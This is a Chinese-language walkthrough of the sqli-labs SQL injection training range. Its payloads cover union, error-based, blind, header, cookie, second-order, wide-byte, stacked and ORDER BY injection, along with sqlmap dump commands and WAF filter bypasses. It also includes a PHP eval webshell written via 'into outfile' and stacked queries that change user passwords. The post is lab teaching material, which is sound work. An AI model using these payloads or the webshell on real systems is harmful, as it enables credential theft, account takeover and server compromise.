---
title: sqli-labs
pinned: false
published: 2026-10-13
updated: 2026-11-03
description: 本篇介绍sqli-labs靶场的通关教程
tags: [sql注入]
category: 靶场
---


## 关于 SQL 注入

**1.找到可能存在注入点的地方**

每个前后端交互的地方都有可能存在注入点

**2.判断闭合及注释方式**

**3.有无回显，报错及报错方式**

此步骤将决定了使用哪种注入方式

**4.测试列数及回显位**

此步骤仅用于联合注入

**5.探测数据库指纹**

本篇所有关卡都是 MySQL。指纹一般看 `version()` / `@@version` 的返回值，或者报错信息里带出的版本号。

**6.使用查询语句**


## GET-联合注入

源代码是：

    $sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";

假如我们输入`?id=0' union select 1,2,3--+`

注：`union select` 后面的列数必须和前半句完全一致；只有需要从别的表取数时才补 `from ... where ...`，单纯探回显位写 `union select 1,2,3` 就够。

拼接入源代码就会变成：

    $sql="SELECT * FROM users WHERE id='0' union select 1,2,3 -- LIMIT 0,1";

而union要求前后select的列数一致，这也是为什么联合查询我们要先判断列数

### less-1

**1.判断是否有回显及闭合方式**

当输入`id=1`时，页面有回显

经过尝试发现是单引号闭合，即`?id=1'--+`


**2.判断列数**

![](<https://img.remit.ee/i/EUoE8LCnC1wh>)

**3.回显位**

![](<https://img.remit.ee/i/ffQFUQzhgyDY>)

注意这里用 `-1`（也可以用 `0`）

原因：源码里有 `LIMIT 0,1`，`id=1` 时第一行结果已经占住了唯一那行，union 出来的 1,2,3 根本没机会显示。

**4.数据**

表名：

    ?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+

![](<https://img.remit.ee/i/bQkjenwqM6M3>)



注：`group_concat()` 把多行数据拼成一整行，默认用逗号分隔；`concat()` 只是把同一行里的多个列拼起来，行数不变。回显位只有一个、却要一次取出多行时用 `group_concat()`；要按行逐条看时用 `concat()` 配 `limit`。

字段名：

我们要的是`users`表里的内容

    ?id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'--+

![](<https://img.remit.ee/i/YWebqhAMpeIl>)

数据名：

    ?id=-1' union select 1,2,group_concat(username,' ',password) from users--+

![](<https://img.remit.ee/i/UoKos8jnvVlh>)

### less-2

数字型，不需要闭合，payload 直接接在后面，如 `?id=1 and 1=1`

### less-3

闭合方式是 `')`，payload 形如 `?id=1')--+`

### less-4

闭合方式是 `")`，payload 形如 `?id=1")--+`

## GET-报错注入

### less-5

**1.判断是否有回显及闭合方式**

当输入`?id=1`时，页面只显示`You are in...`,并没有回显信息

经过尝试发现闭合方式：`'`

![](https://picgocloud.com/m/6b44f05f-a93f-482d-a7bf-8e5060228ded.png)

**2. 判断是否返回错误信息**

输入：

    ?id=1' and updatexml(1,concat('~',(select database())),1)--+

![](https://picgocloud.com/m/3e9f3656-42e3-4f5a-9064-3577e772d5eb.png)

发现页面返回错误信息，可以使用报错注入

注：`select database()`应使用`()`包裹，即`(select database())` `select`默认输出的是一张表，而`concat()`需要的是'值',所以要用括号把`select`的内容转变为'值'

**3.获取表名**

因为我们在上一步判断页面是否返回错误信息时，已经获取到了库名，所以开始获取表名

    ?id=1' and updatexml(1,concat('~',(select group_concat(table_name) from information_schema.tables where table_schema=database())),1)--+

![](https://picgocloud.com/m/71766e40-88fb-410c-946c-18b916dff886.png)

**4.获取字段名**

    ?id=1' and updatexml(1,concat('~',(select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users')),1)--+

![](https://picgocloud.com/m/cbafc8d5-38bf-4d76-932c-1928153e111c.png)

**5.获取数据**

    ?id=1' and updatexml(1,concat('~',(select group_concat(username,' ',password) from users)),1)--+

![](https://picgocloud.com/m/65fcc4b3-bf9e-4960-b102-36d074520dd4.png)

注：`group_concat(username,' ',password)`在`username`和`password`中间要加内容，例如`'='` `' '`，否则二者数据将会连接在一起无法辨认

发现页面不能像前几关那样显示全部数据：`updatexml()` 的报错信息里最多只带出 32 个字符。可以用 `substr()` 分段截取，也可以改用 `limit` 子句一行一行查。

* substr(字符串, 起始位置, 截取长度) 适合超长字符串

一般只截取 15 到 20 个字符

    ?id=1' and updatexml(1,concat('~',substr((select group_concat(username,' ',password) from users),1,15)),1)--+

![](https://picgocloud.com/m/f474315b-fb76-45f1-93a5-00396e1084fb.png)

接着将`1,15`换为`16,15` `31,15`... 我们就能查到全部数据

* limit x,1 跳过x行取1行

注:`group_concat()`会把多行压成一行，导致`limit`失效 所以必须用普通的`concat()`配合`limit`

    ?id=1' and updatexml(1,concat('~',(select concat(username,' ',password) from users limit 0,1)),1)--+

![](https://picgocloud.com/m/c2f8e3fc-67df-4f63-96bd-f6e2e503ae76.png)

由此得到了第一行数据，接着替换x的值我们就可以得到全部的数据

### less-6

双引号闭合`"`


## GET-布尔盲注

### less-7

发现闭合方式是 `'))`，payload 形如 `?id=1'))--+`

尝试用报错注入：

![](https://picgocloud.com/m/f9118f0a-d006-423e-b302-2f75ef6558c7.png)

页面上不能返回具体的错误信息，因此使用布尔盲注

**1.盲注库名**

首先判断盲注数据库名长度

    ?id=1')) and length(database())=8--+

接着盲注库名

    ?id=1')) and substr(database(),1,1)='s'--+
    ?id=1')) and substr(database(),2,1)='e'--+
    ...
    ?id=1')) and substr(database(),8,1)='y'--+

得到数据库名为`security`

这一步可省略，因为后面我们可以直接把库名替换成`database()`,结果一样

**2.盲注表名**

首先判断 `security` 库里表的数量

    ?id=1')) and (select count(table_name) from information_schema.tables where table_schema=database())=4--+

第一张表的长度

    ?id=1')) and length((select table_name from information_schema.tables where table_schema=database() limit 0,1))=6--+

表名

    ?id=1')) and substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1)='e'--+
    ?id=1')) and substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),2,1)='m'--+
    ...

得到第一张表的名字是`emails`

通过更改limit值，可以推出其余三个表名`referers` `uagents` `users`

**3.盲注列名(字段名)**

首先还是判断列的数量

    ?id=1')) and (select count(column_name) from information_schema.columns where table_schema=database() and table_name='users')=3--+

第一列列名长度

    ?id=1')) and length((select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 0,1))=2--+

列名

    ?id=1')) and (substr((select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 0,1),1,1))='i'--+
    ?id=1')) and (substr((select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 0,1),2,1))='d'--+

同样的方法得到三列列名分别是`id` `username` `password`

**4.盲注数据**

表中用户数量

    ?id=1')) and (select count(*) from users)=13--+

我们要得到`username`和`password`两列的数据

第一个用户名的长度

    ?id=1')) and length((select username from users limit 0,1))=4--+

第一个用户名

    ?id=1')) and (substr((select username from users limit 0,1),1,1))='D'--+
    ?id=1')) and (substr((select username from users limit 0,1),2,1))='u'--+
    ...
得到第一个用户名 `Dumb`

第一个密码长度

    ?id=1')) and length((select password from users limit 0,1))=4--+

第一个密码

    ?id=1')) and (substr((select password from users limit 0,1),1,1))='D'--+
    ?id=1')) and (substr((select password from users limit 0,1),2,1))='u'--+
    ...
得到第一个密码 `Dumb`

还是通过更改 `limit` 可以得到其余 12 个用户名及密码

**本关的标准解法其实是 `into outfile`**：把一句话木马写进 web 目录，直接 getshell（获取服务器权限），布尔盲注只是通用手段。

    ?id=1')) union select 1,2,'<?php @eval($_POST[1]);?>' into outfile 'D:/phpstudy_pro/WWW/shell.php'--+

前提是 MySQL 的 `secure_file_priv` 允许写这个目录，而且你知道站点的可写路径。

### less-8

闭合方式是单引号 `'`，payload 形如 `?id=1'--+`

原理同less-7

这里使用工具sqlmap进行快速破解

打开kali虚拟机

**1.指定注入点**

    sqlmap -u "http://192.168.170.1/sql/Less-8/?id=1'"

![](<https://img.remit.ee/i/TivIRB8uGaL0>)
![](<https://img.remit.ee/i/Zw4kCq9rNGT6>)

可以看到数据库版本等信息

**2.获取全部数据库**

    sqlmap -u "http://192.168.170.1/sql/Less-8/?id=1'" --dbs

![](<https://img.remit.ee/i/evergcIhuRLd>)

获取当前数据库

     sqlmap -u "http://192.168.170.1/sql/Less-8/?id=1'" --current-db

![](<https://img.remit.ee/i/WPa5bHnbijM8>)

可以看到是`security`

**3.获取表**

    sqlmap -u "http://192.168.170.1/sql/Less-8/?id=1'" -D 'security' --tables

![](<https://img.remit.ee/i/hQqyGqtlO6U7>)

可以看到表的数量及各自的名称

**4.获取字段**

    sqlmap -u "http://192.168.170.1/sql/Less-8/?id=1'" -D 'security' -T 'users' --columns

![](<https://img.remit.ee/i/HBEr5WLYybUt>)

**5.获取数据**

    sqlmap -u "http://192.168.170.1/sql/Less-8/?id=1'" -D 'security' -T 'users' -C 'username,password' --dump

![](<https://img.remit.ee/i/TCmLm6XllzJD>)

## GET-时间盲注
### less-9

发现无论我们输入什么页面都不能返回错误信息，因此考虑时间盲注

![](https://picgocloud.com/m/624d06f9-d985-431f-b325-d9cb009d8b35.png)

我们构造

    ?id=1' and if(1=1,sleep(5),1)--+

发现页面延迟了5s才返回信息

那么就判断出了闭合方式

**1.库名**

长度：

    ?id=1'and if(length((select database()))=8,sleep(5),1)--+

名称：

    ?id=1' and if(substr(database(),1,1)='s',sleep(5),1)--+
    ?id=1' and if(substr(database(),2,1)='e',sleep(5),1)--+
    ...

**2.表名**

库中表的数量

    ?id=1' and if((select count(table_name) from information_schema.tables where table_schema=database())=4,sleep(5),1) --+

第一张表长度

    ?id=1' and if(length((select table_name from information_schema.tables where table_schema=database() limit 0,1))=6,sleep(5),1) --+

第一张表的名称

    ?id=1' and if(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1)='e',sleep(5),1) --+
    ?id=1' and if(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),2,1)='m',sleep(5),1) --+
    ...

**3.字段名**

表中字段数量

    ?id=1' and if((select count(column_name) from information_schema.columns where table_schema=database() and table_name='users')=3,sleep(5),1) --+

第一个字段的长度

    ?id=1' and if(length((select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 0,1))=2,sleep(5),1) --+

第一个字段名称

    ?id=1' and if(substr((select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 0,1),1,1)='i',sleep(5),1) --+
    ...

**4.数据**

表中用户数量

    ?id=1' and if((select count(*) from security.users)=13,sleep(5),1)--+

`username` 字段第一条记录的长度

    ?id=1' and if(length((select username from users limit 0,1))=4,sleep(5),1) --+

`username` 字段第一条记录的名称

    ?id=1' and if((substr((select username from users limit 0,1),1,1))='D',sleep(5),1) --+
    ...

### less-10

同less-9一致，仅闭合方式不同`"`

## POST-联合注入
### less-11

**1.判断闭合方式**

先是闭合方式：单引号 `'`

然后是末尾的注释：POST 表单里 `--+` 经常失效（末尾的空格容易被吞掉），换用 `#` 更稳。

    ' #

![](https://picgocloud.com/m/30a094a6-2f07-4e6d-872f-1844b2f2ff02.png)


**2.判断有无回显**

我们在输入框输入

    username: ' or 1=1#    
    password: 任意（会被 # 注释掉）       

注：`' or 1=1#`是万能密码，保证`username`一定是对的，开头的闭合方式`'`不是一成不变的，要根据不同的闭合方式更改

less-11后端大致代码：

    $sql = "SELECT username, password FROM users WHERE username='$uname' AND password='$pass' LIMIT 0,1";
    $result = mysqli_query($con, $sql);
    $row = mysqli_fetch_array($result);
    if($row) {
    echo "Your Login name: " . $row['username']; 
    echo "Your Password: " . $row['password']; 
    }

注：可以看到，`#`会把`password`那一部分的验证条件注释掉，因此无论我们在`password`这一栏输入什么都是正确的。这一栏基本不用管，留空就行，只在`username`这一栏输入查询语句

输入后我们可以看到页面有回显

![](https://picgocloud.com/m/41eab142-af5e-4a8c-932c-1e22181b4015.png)

**3.判断列数及回显位**

    ' order by 2#

页面正常

回显位：

    ' union select 1,2#

![](https://picgocloud.com/m/3aa1945f-69f7-4778-b2fa-52de9ab34e64.png)

**4.获取数据**

找到了回显位，接下来就能得到想要的内容

表名：

    ' union select group_concat(table_name),1 from information_schema.tables where table_schema=database()#

![](https://picgocloud.com/m/c71fc545-af18-4a8d-9d7d-d6655c03aeee.png)



字段名：

    ' union select group_concat(column_name),1 from information_schema.columns where table_schema=database() and table_name='users'#

![](https://picgocloud.com/m/c257a5eb-8e4f-4078-a805-30ef4d49298a.png)

数据：

    ' union select group_concat(username,' ',password),1 from users #

![](https://picgocloud.com/m/454e5df3-9f83-49bb-8137-d9957bf17714.png)

### less-12

闭合方式：`")`

## POST-报错注入

### less-13

**1.判断闭合方式**

经过尝试发现闭合方式：`')`

**2.判断有无回显**

在`username`输入框输入万能密码：

    ') or 1=1 #

![](https://picgocloud.com/m/7d9c84d7-8851-4ea8-bf08-0721170705ee.png)

发现页面并没有返回信息，因此可以考虑报错注入或盲注

**3.判断报错是否返回错误信息**

在输入框输入

    ') and updatexml(1,concat('~',(select database())),1)#

![](https://picgocloud.com/m/4dd3d7eb-46c2-427b-8565-71ee1dded011.png)

发现页面返回错误信息，因此我们使用报错注入

**4.获取表名**

输入

    ') and updatexml(1,concat('~',(select group_concat(table_name) from information_schema.tables where table_schema=database())),1)#

![](https://picgocloud.com/m/275951f9-458e-4375-a10b-d973b135c234.png)

**5.获取字段**

输入

    ') and updatexml(1,concat('~',(select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users')),1)#

![](https://picgocloud.com/m/6569dc85-836b-4198-aeb7-c1f38abdfec2.png)

**6.获取数据**

输入

    ') and updatexml(1,concat('~',(select group_concat(username,' ',password) from users)),1)#

![](https://picgocloud.com/m/16d4e577-5e2c-4adb-b232-645ecd4965eb.png)

### less-14

闭合方式：`"`

## POST-布尔盲注

### less-15

还是先判断闭合方式，但是发现用以往判断闭合方式的方法似乎不管用，常用的闭合方式全部尝试完发现页面始终没有返回登陆成功的信息

输入`'`报错，输入`'#`依旧报错

我们直接使用万能密码判断闭合方式

    ' or 1=1#

![](https://picgocloud.com/m/2ce4a6a4-da5b-46df-bc2a-1537d0f7b72a.png)

我们可以看到页面返回登陆成功的信息，并且没有回显，页面也不能返回错误信息，因此使用布尔盲注

所以为单引号闭合

用万能密码的好处是：我们不仅能判断出闭合方式，同时还能判断出页面是否存在回显  此方式更为稳妥

那么接下来的步骤就与less-7几乎一模一样，仅仅更换一下闭合方式及末尾的注释方式

特别注意：

    ' or length(database())=8 #

我们并不知道用户名是什么，所以不能使用`and`

### less-16

闭合方式是 `")`

## POST-过滤+报错注入

### less-17

注入点在 `password`：源码把 `$passwd` 直接拼进查询，而 `username` 过了 `check_input()` 的转义，所以要填一个真实存在的用户名（如 `admin`），再把 payload 放在 password 里。

payload 形如：

    1' and updatexml(1,concat(0x7e,database()),1)#

本关是改密码的逻辑，注入成功后还能顺带把别人的密码改掉。

## 请求头注入

### User-Agent less-18

页面上会显示我们的 IP → 说明登录信息被记录 → 记录进了数据库 → 可能存在注入

源代码

![](https://picgocloud.com/m/184bc43a-1f80-4009-918c-ff8f9328dd3e.png)

这里就是 `uagent` 的来源：`$_SERVER['HTTP_USER_AGENT']` 请求头

所以我们注入点就是user_agent

![](https://picgocloud.com/m/8674b5fc-bd43-41a7-83a9-c626d5f11bf8.png)

`uagent`（即 User-Agent）和 `IP` 都是从 HTTP 请求头直接取来、直接交给 `INSERT` 的，没有经过转义。

而`uname` `passwd`都经过了`check_input`函数的一系列转义，导致我们输入`'`等不能导致语句闭合，在 username 和 password 上注入这条路就被封死了

`insert`的作用：登录成功后，把这一次登录的"访问上下文"记录到`uagents` 表里

这在真实系统里叫 审计日志 / 行为记录

找到了注入点接下来利用报错注入

抓包，把 payload 写进 User-Agent，这个值就是 `$uagent`

    ',updatexml(1,concat(0x7e,database()),1),1)#

（源码是 `INSERT INTO uagents(uagent, ip_address, username) VALUES ('$uagent', '$IP', '$uname')`：先用 `'` 闭合第一个值，再在第二个值的位置执行报错函数，最后用 `#` 把后面的 `', '$IP', '$uname')` 注释掉。）

![](https://picgocloud.com/m/6bcbb935-38e9-4bb4-bdbd-184c706ff17a.png)

### REFERER less-19

![](https://picgocloud.com/m/21d5fd89-cfe4-432e-8035-d13bf2f71f02.png)

注入点是`referer`

## Cookie注入

### less-20

网页上输入的 uname（`$_POST['uname']` ）虽然人为可控，但被`check_input()` 过滤了，所以不是注入点；

而`$_COOKIE['uname']` 同样人为可控、却完全没处理，直接拼进`WHERE username='$cookee'` ，这才是注入点

报错注入、联合注入均可

### 编码绕过 less-21

cookie 里的值是 base64 编码的，payload 要先 base64 再放进 Cookie；base64 末尾的 `=` 在 Burp 里可能要写成 `%3D`

闭合方式是 `')`

### less-22

闭合方式是 `"`

## 过滤

当逻辑运算符，注释符，空格被过滤，要绕过

方法不止一种，满足闭合条件即可

### 注释绕过 less-23

注释不再管用，所以要想办法闭合语句

    ?id=1' and '1'='1

联合查询

    ?id=-1' union select 1,2,3 and '1'='1

![](https://picgocloud.com/m/42a52398-6b89-4613-b9f6-c484d00f32a8.png)

第 3 位的 `3 and '1'='1` 只是一个布尔表达式，AND 的结果只能是 0/1；如果在那里放 `database()`，`'security'` 在数字上下文里算作 0，`0 and 1` 结果还是 0。所以能用的回显位只有第 2 位。

另一种写法是把闭合交给源码末尾那个引号，不写 AND：

    ?id=-1' union select 1,2,'3

### 二阶注入 less-24

总体思路：

注册：用户名填 `admin'#`（密码随意），库里存下的就是 `admin'#` 这个字符串

登录：用 `admin'#` + 刚才的密码登录，登录后 `$_SESSION['username']` 就是 `admin'#`

改密码：在登录后的页面提交一个新密码

    UPDATE users SET PASSWORD='新密码' WHERE username='admin'#' AND password='...'

实际执行 → UPDATE users SET PASSWORD='新密码' WHERE username='admin'

于是 admin 的密码被改成新密码，用 admin + 新密码就能登录。

要点：第一次入库时数据是“干净”的，危险发生在**第二次拼接**——这就是二阶注入。 

### 双写绕过 less-25

本关只过滤 `or` 和 `and`（不区分大小写），注释符没被过滤

所以 `or` 写 `oorr`、`and` 写 `aANDnd`（中间的 `or`/`and` 被删掉后，前后两半正好重新拼出来）

说白了：过滤只删一遍，删完刚好又能拼回一个 `or`。

这种手法只在“只过滤一次”的防御下有效；如果 WAF 循环替换到干净，双写就失效了。

联合注入

### less-26

过滤 `or`/`and`、所有空白、`--`、`#`、`/*`，以及反斜杠 `\`

可采用双写绕过

用 `()` 代替空格（如 `union(select(1),2,3)`）

    ?id=0'union(select(1),2,3);%00

    ?id=1'aandnd(updatexml(1,concat(0x7e,database()),1))anandd'1=1



### less-26a

闭合方式是 `')`

    ?id=0')union(select(1),2,'3

回显位只有第 2 位，放第 3 位不会回显：

    ?id=0')union(select(1),2,3);%00

联合、报错均可

和 less-23 一样：注释被过滤时，可以在 payload 末尾补一个引号，去和源码里剩下的引号闭合。

### less-27

过滤 `union`、`select`、注释符和空格。名单逐个列了 `select`/`Select`/`SELECT`、`union`/`Union`/`UNION`，所以这几种写法都不能直接用；混合写法（`selecT`、`uNion`）不在名单里，双写也能绕过。

    ?id=0'uNion(selecT(1),2,3);%00

联合、报错均可

### less-27a

闭合方式是 `"`

### less-28

过滤 `union` 和 `select`

    ?id=0')uNion(selecT(1),2,3);%00

## HTTP参数过滤

### less-29

绕过WAF

    ?id=1&id=0' union select 1,database(),3--+

WAF识别第一个参数，`id=1`，是无害的，放行

PHP识别第二个参数`id=0' union select 1,database(),3--+`

### less-30

闭合方式：`"`

### less-31

闭合方式：`")`

## 宽字节注入

1 字节 = 8 位 = 2 个十六进制数字

英文 1 字节；汉字在 GBK 里 2 字节，在 UTF-8 里 3 字节

A-->0x41-->0100 0001

GBK 的首字节范围是 0x81–0xFE，尾字节范围是 0x40–0xFE（0x7F 除外）。0xDF 0x5C 正好是一个合法的 GBK 双字节字符，所以 MySQL 的词法分析器把这两个字节当成一个汉字读掉，后面的 0x27 就不再被转义，成了一条真正的引号。

UTF-8 的续字节范围是 0x80–0xBF，0x5C 不在这个范围里，所以 0xC2 0x5C 这种组合不合法，0x5C 永远被当作独立的反斜杠。这就是宽字节注入只在 GBK、GB2312、GB18030 这类“尾字节可以落在 0x40–0x7E”的编码里成立的原因。

### less-32

addslashes()会在`'`前加上`\`进行转义，目的是将`'`视作普通的字符而不是界定符 **本质是加0x5c**

我们要做的就是在`\`前加一个字符，使其组合成一个汉字 这个字节要在 0x80 以上（GBK 首字节 0x81–0xFE），如 `%ab`、`%df`

GBK编码会将两个字符认为一个汉字

具体流程如下：

    ' --> \' --> %5c%27 --> %df%5c%27

%df%5c被当作一个汉字，此时%27也就是`'`就被孤立出来

    ?id=0%df' union select 1,2,3--+

我们在用联合注入查询字段名的时候

    ?id=0%df' union select 1,2,group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'--+

这里不能直接写 `'users'`：两个引号都会被 addslashes 加上 `\`，要写就得在**每个引号前**都补 `%df`，拼出来既难读又容易错。

可以将users转为十六进制表示:table_name=0x7573657273

或通过char():table_name=char(117,115,101,114,115)

### less-33

同less-32

### less-34

要抓包，在 Burp 的原始 body 里直接写编码后的 payload；在表单里输 `%df'` 是没用的：

| 环节 | 表单里输入 `%df'` | Burp 原始 body 里写 `%df%27` |
|--|--|--|
| 实际发出的 body | `%25df%27`（`%` 和 `'` 被再次 URL 编码） | `%df%27`（编码由你控制） |
| PHP 解码后 | `0x25 0x64 0x66 0x27`，四个普通字符 | `0xDF 0x27` |
| addslashes 之后 | `25 64 66 5c 27`，宽字节不成立 | `DF 5C 27`，`DF 5C` 被当成 GBK 汉字，引号逃逸 |

所以宽字节注入只认原始字节：请求体里的单引号必须写成 `%27`，否则转义链走不到 `0xDF 0x5C` 那一步。

### less-35

数字型注入

### less-36

用 `mysql_real_escape_string()` 转义特殊字符

`mysql_real_escape_string()` 会先读当前连接字符集（GBK、UTF-8…），再按这个字符集理解多字节字符，所以理论上比 `addslashes()` 更安全。

比如，

    mysql_query("SET NAMES gbk");                     // ① 先把连接字符集切到 GBK
    $id = mysql_real_escape_string($_GET['id']);      // ② 再转义
此时函数知道是 GBK，于是会正确地把 `\` 转成 `\\`，宽字节注入就被挡掉了

但这关的顺序反了：**先转义、后 `SET NAMES gbk`**。转义时函数还以为连接是 latin1，照样只加 `\`，`%df%5c%27` 依旧成立。

    ?id=0%df' union select 1,2,3--+

### less-37

POST 方式，转义函数换成了 `mysql_real_escape_string()`，但和 less-34 一样要在 Burp 原始 body 里手写 `%df%27`。



## 堆叠注入

利用 `;` 让一次请求执行多条 SQL 语句

* 目标存在sql注入漏洞
* 目标未对`;`进行过滤
* 后端必须用了 `mysqli_multi_query()` 这类允许多语句执行的函数

可以在注入点后跟一个 `select` 试探是否支持堆叠：

    ?id=1; select 1--+

正常显示说明可以，报错说明不可以

堆叠注入天生不适合"读"数据，因为后端只消费第一个结果集。它的强项是"写"——INSERT/UPDATE/DELETE/CREATE 这些根本不需要回显的动作

堆叠和UNION互补 ——UNION 读、堆叠写

eg:
payload：`?id=1'; select database(); --+`

拼进`$sql` 后，`mysqli_multi_query` 按分号拆成两条：

    select * from users where id='1' limit 0,1   ← 产生【结果集A】
    select database()                              ← 产生【结果集B】

* 结果集A = id=1 那行的数据（`Dumb / Dumb` ）
* 结果集B =`security`

代码里的 `mysqli_store_result()` 取的是结果集 A（第一个），并回显它的第一行

语句照样执行了，只是结果集 B 被丢弃

以下几关也能用联合注入找到信息，但这几关主要是利用堆叠注入修改数据

### less-38

    ?id=1';update users set password='123456' where username='Dumb'--+

### less-39

数字型注入

### less-40

闭合方式是 `')`

### less-41

同 less-39；有回显，但不返回报错

### less-42

注入点在 `password`，没有回显

    '; update users set password='123' where username='admin'#

### less-43

同 less-42，闭合方式是 `')`

### less-44

不能返回错误信息，可利用布尔盲注读数据

    'or length(database())=8 #

### less-45

闭合方式是 `')`


## order by 注入

注入点从`where` 换到了`order by` ，这直接导致 union 彻底废了

因为在sql查询语句里有严格的顺序：

    SELECT 列清单 FROM 表 WHERE 条件 GROUP BY ... ORDER BY ... LIMIT ...;

order by 始终在最后执行

所以不能再用联合注入，否则语法错误

这里参数也从`id`切换到`sort`

可以利用报错盲注等

### less-46、47

![](https://picgocloud.com/m/c068b8c0-244a-4dff-948a-2b3af0225826.png)

输入不同的 `sort` 值，表就会按不同顺序排列

less-46 是数字型，可以直接输入：

    ?sort=updatexml(1,concat('~',database()),1)

less-47 是单引号闭合，payload 要在前面补一个 `'`。

### less-48

没有报错信息，利用盲注

这里不再靠页面的“对错”判断，而是看表按哪一列排序，以此判断条件真假

因此我们可以使用`if()`:

![](https://picgocloud.com/m/8bdf5656-b06f-43df-b1e6-0dddef4c2ab4.png)

![](https://picgocloud.com/m/8a08102b-63d6-4487-b8f0-eab68a49cf63.png)

所以我们就可以构造：

    ?sort=if(length(database())=8,id,password)

### less-49

不能写:

    ?sort=1' and if(1=1,id,password)--+

![](https://picgocloud.com/m/1ae842e6-d872-47e5-95ec-9f46ef4198a1.png)

![](https://picgocloud.com/m/548adce5-3756-4b54-9f09-99dde17ae2b6.png)

`ORDER BY` 要的是一个排序依据，而 `A and B` 的结果恒为布尔值（0/1），拿不到 `id`/`password` 的排序效果：`if()` 的值确实被算出来了，却被 AND 吞成了布尔。

所以要换成**没有返回值**的函数，用 `sleep()` 的时间差来判断。

时间盲注

    ?sort=1' and if(length(database())>5,sleep(3),1)--+

注：`order by` 会对每一行计算排序表达式，所以 `sleep(3)` 不是执行一次，而是每行一次：users 表有 13 行，就是 39 秒

39 秒已经贴着默认的 40 秒（Apache 用 mod_fcgid，`FcgidIOTimeout` 默认 40 秒，phpStudy 里没显式改），再慢一点就会被杀掉 PHP 进程，返回 phpStudy 那个 500 错误页

所以改为sleep(1)

or

用`dual`加条件，把 sleep 放进标量子查询里：

    ?sort=1' and (select sleep(3) from dual where length(database())=8)--+

    ?sort=1' and (select sleep(3) from dual where (select count(table_name) from information_schema.tables where table_schema=database())=4)--+

`dual`：只有一行的虚拟表，专门给不需要真实表的 `select` 提供 `from`；

最有价值的场景：**select 函数() from dual where 条件**，条件为假时函数不执行；（时间盲注优选）

（其实这里的`from dual`可加可不加）

因为只有一行，函数只执行一次，不会按结果行数累加；


### less-50、51

less-50 数字型、less-51 单引号

有报错，可堆叠

    ?sort=updatexml(1,concat('~',database()),1)--+

    ?sort=1;update users set password='666' where password='Dumb'--+



### less-52、53

less-52 数字型、less-53 单引号

无报错，可堆叠


## Challenges

### less-54 ~ 57

表名和字段名是随机生成的

我们要做的就是在 10 次请求之内爆出 `secret_XXX` 字段里的数据，再提交表单

less-54 `'`、less-55 数字型（带括号）、less-56 `')`、less-57 `")`

无报错信息

联合查询

### less-58 ~ 61

less-58 `'`、less-59 数字型、less-60 `")`、less-61 `'))`

报错注入

要求5步之内

1.看回显

2.看报错：先输一个单引号，有报错就能判断闭合方式；没反应再换双引号

也可以把 1、2 合并，直接输入 `?id=1'` 看页面反应

3.表名

4.字段名

5.数据

### less-62 ~ 65

less-62 `')`、less-63 `'`、less-64 `'))`、less-65 `")`

借用这几关页面自带的 13 种回显，把一个字节一次问出来，而不是一位一位地二分。

Less-62 到 65 里有一个固定的数组，页面把你输入的 `?id=x` 当索引用，返回数组里对应的值，于是“回显”变成了 13 路判定；真实数据只能靠 union 子查询 + 页面映射一点一点问出来。

payload:

    ?id=0') union select (ASCII(SUBSTR((子查询),1,1)) DIV 10),2,3--+
    ?id=0') union select (ASCII(SUBSTR((子查询),1,1)) MOD 10),2,3--+

原理：

高位(即十位/百位)：x div 10 意思是x里有几个10

eg:127 div 10 = 12

低位(即个位)：x mod 10 相当于x % 10 取余

ASCII 最大到 127：`DIV 10` 落在 0 到 12，共 13 种；`MOD 10` 落在 0 到 9，共 10 种。

![](https://picgocloud.com/m/95f6dc2a-9e60-4954-bc68-380df75953e0.png)

这几关页面的 13 种回显，正好覆盖 `DIV 10` 的 0 到 12 全部结果。

思路：

以前：一次请求一种结果，靠猜；

现在：一次请求 13 种结果，直接读。

![](https://picgocloud.com/m/446371a3-1635-4b72-8e3b-f23bad9acaf3.png)

库名长度：

    ?id=0') union select (length(database())),2,3--+

![](https://picgocloud.com/m/0e73491b-679f-4833-97a7-d3dc2b28ca23.png)

根据返回的数据得到库名长度为 10（`challenges`）

表名：

    ?id=0') union select (ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1)) div 10),2,3--+

页面返回 11，说明 ASCII 值落在 110 到 119 之间

    ?id=0') union select (ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1)) mod 10),2,3--+

返回 1，说明个位是 1
    
综上，我们就得到了表名的第一个字母

字段：

长度：按理也要 div/mod，但字段名长度小于 13，直接看回显就能读出数字。

    ?id=0') union select (length((select column_name from information_schema.columns where table_schema=database() and table_name='表名' limit 2,1))),2,3--+


名：

因为我们已经知道要查字段名的前缀“secret_”，所以不用逐位猜前缀，直接从第 8 位开始查（`secret_` 占 7 位）

    ?id=0') union select (ascii(substr((select column_name from information_schema.columns where table_schema=database() and table_name='表名' and column_name like 'secret_%' limit 0,1),8,1)) div 10),2,3--+
    ?id=0') union select (ascii(substr((select column_name from information_schema.columns where table_schema=database() and table_name='表名' and column_name like 'secret_%' limit 0,1),8,1)) mod 10),2,3--+

数据：

长度：

    ?id=0') union select (length((select 字段名 from 表名 where id=1)) div 10),2,3--+
    ?id=0') union select (length((select 字段名 from 表名 where id=1)) mod 10),2,3--+

名：

    ?id=0') union select (ascii(substr((select 字段名 from 表名 where id=1),1,1)) div 10),2,3--+
    ?id=0') union select (ascii(substr((select 字段名 from 表名 where id=1),1,1)) mod 10),2,3--+

